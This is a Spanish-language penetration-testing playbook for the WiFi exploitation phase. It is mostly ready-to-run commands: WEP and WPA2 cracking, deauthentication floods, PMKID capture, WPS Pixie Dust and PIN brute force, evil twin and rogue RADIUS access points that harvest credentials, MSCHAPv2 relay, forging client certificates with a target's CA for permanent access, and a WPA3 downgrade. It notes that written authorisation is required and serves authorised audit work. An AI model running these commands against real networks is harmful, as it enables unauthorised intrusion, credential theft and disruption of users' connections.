# Fase 4 — Explotacion

**Prerequisito:** Autorizacion escrita que incluya tecnicas activas.

---

## 6.1 WEP — ARP Replay

```bash
# Capturar trafico
airodump-ng -c [CH] --bssid [BSSID] -w wep_cap wlan0mon

# Acelerar con inyeccion
aireplay-ng -1 0 -a [BSSID] -h [MAC_TUYA] wlan0mon   # fake auth
aireplay-ng -3 -b [BSSID] -h [MAC_TUYA] wlan0mon     # ARP replay

# Crackear cuando #Data > 10000
aircrack-ng wep_cap.cap
# KEY FOUND! [XX:XX:XX:XX:XX]
```

---

## 6.2 WPA2 — Handshake + Crackeo

```bash
# Captura
airodump-ng -c [CH] --bssid [BSSID] -w /tmp/hs wlan0mon &

# Forzar handshake
aireplay-ng -0 5 -a [BSSID] -c [MAC_CLIENTE] wlan0mon   # cliente especifico
aireplay-ng -0 10 -a [BSSID] wlan0mon                    # broadcast

# Verificar
aircrack-ng /tmp/hs.cap   # buscar: "WPA (1 handshake)"

# Convertir para hashcat
hcxpcapngtool -o /tmp/hash.hc22000 /tmp/hs.cap
```

### Estrategia de crackeo (orden de efectividad)

```bash
# 1. Defaults ISP (~segundos)
hashcat -m 22000 /tmp/hash.hc22000 isp_defaults.txt

# 2. Top WiFi comunes (~segundos)
hashcat -m 22000 /tmp/hash.hc22000 top_wifi.txt

# 3. Rockyou + best64 (~minutos con GPU)
hashcat -m 22000 /tmp/hash.hc22000 /usr/share/wordlists/rockyou.txt \
  -r /usr/share/hashcat/rules/best64.rule

# 4. Fuerza bruta 8-10 digitos (~minutos)
hashcat -m 22000 /tmp/hash.hc22000 -a 3 ?d?d?d?d?d?d?d?d

# 5. Wordlist contextual (CeWL del sitio de la empresa)
cewl https://[SITIO_EMPRESA] -d 2 -m 6 -w empresa.txt
hashcat -m 22000 /tmp/hash.hc22000 empresa.txt -r best64.rule

# 6. Mascara personalizada (pistas del SSID)
# SSID = "Empresa2024" → probar patron
hashcat -m 22000 /tmp/hash.hc22000 -a 3 empresa?d?d?d?d

# 7. Combinator attack (2 wordlists combinadas)
hashcat -m 22000 /tmp/hash.hc22000 -a 1 words1.txt words2.txt

# 8. OneRuleToRuleThemAll (regla agresiva)
hashcat -m 22000 /tmp/hash.hc22000 /usr/share/wordlists/rockyou.txt \
  -r /usr/share/hashcat/rules/OneRuleToRuleThemAll.rule

# Ver resultado
hashcat -m 22000 /tmp/hash.hc22000 --show
```

---

## 6.3 PMKID — Clientless

```bash
# Captura sin necesidad de clientes
# NOTA: hcxdumptool v6.3.0+ usa -w en vez de -o
echo "[BSSID_sin_colons_MAYUS]" > /tmp/targets.txt
hcxdumptool -i wlan0 \
  --filterlist_ap=/tmp/targets.txt \
  --filtermode=2 \
  -w /tmp/pmkid.pcapng \
  --enable_status=1
# Esperar 30-60s → CTRL+C

# Verificar
hcxpcapngtool -o /tmp/pmkid.hc22000 /tmp/pmkid.pcapng
wc -l /tmp/pmkid.hc22000   # > 0 = exito

# Si 0: AP probablemente no tiene 802.11r → usar handshake clasico

# Crackear (mismo proceso que handshake)
hashcat -m 22000 /tmp/pmkid.hc22000 rockyou.txt -r best64.rule
```

---

## 6.4 WPS — Pixie Dust y PIN BF

```bash
# Detectar primero
wash -i wlan0mon --ignore-fcs

# Pixie Dust (intentar SIEMPRE primero — puede ser instantaneo)
reaver -i wlan0mon -b [BSSID] -vv -K 1 -N
# Exito: [+] WPS PIN: '12345678'  [+] WPA PSK: 'la_contraseña'

# Si Pixie Dust falla: PIN BF con delay anti-lockout
reaver -i wlan0mon -b [BSSID] -vv -d 10 -r 3:60
bully wlan0mon -b [BSSID] -d -v 3         # alternativa bully
bully wlan0mon -b [BSSID] -L -v 3         # ignorar lock temporal
```

---

## 6.5 Evil Twin

```bash
# Requiere 2 interfaces WiFi

# Setup
echo 1 > /proc/sys/net/ipv4/ip_forward
iptables -t nat -A POSTROUTING -o eth0 -j MASQUERADE

# Deauth del AP legitimo (continuo)
aireplay-ng -0 0 -a [BSSID_LEGITIMO] wlan0mon &

# Levantar AP falso con bettercap
sudo bettercap -iface wlan1
# En consola bettercap:
set wifi.ap.ssid "NOMBRE_RED_OBJETIVO"
set wifi.ap.channel 6
wifi.ap on
net.sniff on
set net.sniff.output /tmp/evil_twin_cap.pcap

# NOTA ETICA: Documentar que N clientes se conectaron en X minutos.
# NO registrar credenciales reales sin consentimiento explicito.
```

---

## 6.6 Rogue RADIUS — WPA Enterprise

```bash
# Configurar hostapd-wpe
cat > /etc/hostapd-wpe/hostapd-wpe.conf << 'CONF'
interface=wlan0
ssid=[SSID_CORPORATIVO_EXACTO]
hw_mode=g
channel=6
wpa=2
wpa_key_mgmt=WPA-EAP
wpa_pairwise=CCMP
ieee8021x=1
eap_server=1
eap_user_file=/etc/hostapd-wpe/hostapd.eap_user
ca_cert=/etc/hostapd-wpe/certs/ca.pem
server_cert=/etc/hostapd-wpe/certs/server.pem
private_key=/etc/hostapd-wpe/certs/server.key
CONF

hostapd-wpe /etc/hostapd-wpe/hostapd-wpe.conf

# Credenciales MSCHAPv2 capturadas aparecen en pantalla y en:
# /var/log/hostapd-wpe.log
# Formato: username :: CHALLENGE :: RESPONSE

# Crackear MSCHAPv2 (hashcat modo 5600)
hashcat -m 5600 "user::domain:challenge:response" rockyou.txt

# INDICADOR CRITICO: si cliente se conecta SIN advertencia de cert invalido
# → No valida el servidor RADIUS → OWISAM-TR-005 CRITICO
```

---

## 6.6b EAP Relay — Autenticacion sin Credenciales

```bash
# Relay MSCHAPv2: autenticarse en red Enterprise SIN crackear password
# Requiere: 3 interfaces (monitor + rogue AP + sycophant)
# Herramientas: berate_ap + wpa_sycophant
# Ref completa: tools/berate-ap.md

# 1. Preparar certs (usar certs reales del objetivo si posible)
mkdir -p /tmp/berate-certs
# Copiar: hostapd.ca.pem, hostapd.cert.pem, hostapd.key.pem, hostapd.dh.pem

# 2. Config sycophant
cat > /tmp/sycophant.conf << 'EOF'
network={
  ssid="SSID_OBJETIVO"
  scan_ssid=1
  key_mgmt=WPA-EAP
  identity=""
  anonymous_identity=""
  password=""
  eap=PEAP
  phase1="crypto_binding=0 peaplabel=0"
  phase2="auth=MSCHAPV2"
  bssid_blacklist=MAC_DEL_ROGUE_AP
}
EOF

# 3. Lanzar rogue AP con relay
# CRITICO: --wpa-sycophant obligatorio, --mana-eapsuccess PROHIBIDO
berate_ap --eap --mana-wpe --wpa-sycophant \
  --eap-cert-path /tmp/berate-certs \
  -n --no-dnsmasq -c 36 wlan1 SSID_OBJETIVO

# 4. Lanzar sycophant
cd /path/to/wpa_sycophant && ./wpa_sycophant.sh -c /tmp/sycophant.conf -i wlan3

# 5. Deauth en BURSTS (no continuo — interfiere con sycophant)
aireplay-ng -0 5 wlan0mon -a [BSSID_REAL] -c [MAC_CLIENTE]

# 6. Esperar "Authentication succeeded" → DHCP
dhclient wlan3 -v
```

---

## 6.6c EAP-TLS — Generar Certificado Cliente con CA del Objetivo

```bash
# Si tienes acceso al CA del objetivo (key + cert), puedes generar
# certificados cliente validos para EAP-TLS
# Esto permite acceso PERMANENTE sin necesidad de relay

# 1. Generar key + cert firmado por el CA del objetivo
openssl req -new -newkey rsa:2048 -nodes \
  -keyout /tmp/client.key \
  -out /tmp/client.csr \
  -subj "/CN=AttackerClient/O=TargetOrg"

openssl x509 -req -in /tmp/client.csr \
  -CA /path/to/target-ca.crt \
  -CAkey /path/to/target-ca.key \
  -CAcreateserial \
  -out /tmp/client.crt -days 365

# 2. Conectar via EAP-TLS
cat > /tmp/tls-connect.conf << 'EOF'
network={
  ssid="SSID_EAP_TLS"
  key_mgmt=WPA-EAP
  eap=TLS
  identity="DOMAIN\Username"
  ca_cert="/path/to/target-ca.crt"
  client_cert="/tmp/client.crt"
  private_key="/tmp/client.key"
}
EOF

wpa_supplicant -i wlan2 -c /tmp/tls-connect.conf -B
dhclient wlan2

# 3. Acceder a la red
curl http://GATEWAY_IP/
```

---

## 6.7 WPA3 — Ataques

### Transition Mode Downgrade (vector mas practico)

```bash
# Si el AP usa WPA2/WPA3 Transition Mode:
# 1. Montar AP falso que solo anuncia WPA2
# 2. Clientes WPA3 en transition mode aceptan WPA2
# 3. Capturar handshake WPA2 → crackeo clasico

# Detectar Transition Mode:
airodump-ng --band abg wlan0mon
# Buscar: ENC = "WPA2 WPA3" o AUTH = "PSK SAE"

# Ataque: deauth + captura WPA2
aireplay-ng -0 5 -a [BSSID] wlan0mon
# Algunos clientes reconectan via WPA2 en vez de WPA3
```

### Brute Force Online (wacker)

```bash
# Solo viable con passwords muy cortos/comunes
# ~1 intento/segundo = muy lento
python3 wacker.py --wordlist top_wifi.txt \
  --ssid "TARGET" --bssid AA:BB:CC:DD:EE:FF --interface wlan0
```

> Referencia completa WPA3: `references/13-wpa3-mfp.md`

---

## 6.8 Chaining — Ejemplo Completo

```
1. wash → WPS activo en AP corporativo
2. reaver Pixie Dust → PSK en 7 segundos
3. Conectar con PSK obtenida
4. nmap -sn 192.168.1.0/24 → 23 hosts
5. Puerto 631 abierto → impresora HP con creds por defecto
6. Desde impresora → pivot a VLAN corporativa
7. Impacto demostrado: acceso total partiendo de WPS activo
```

---

## Registro de Cada Ataque

```markdown
Tecnica:    WPS Pixie Dust
Objetivo:   BSSID AA:BB:CC:DD:EE:FF ("EmpresaCorp")
Comando:    reaver -i wlan0mon -b AA:BB:CC:DD:EE:FF -vv -K 1 -N
Inicio:     2026-03-11 10:23:45
Fin:        2026-03-11 10:23:52
Duracion:   7 segundos
Resultado:  EXITO — PSK obtenida
Evidencia:  /audit/2026-03-11/empresa/screenshots/wps_pixie_dust.png
Impacto:    Acceso completo a red corporativa
```
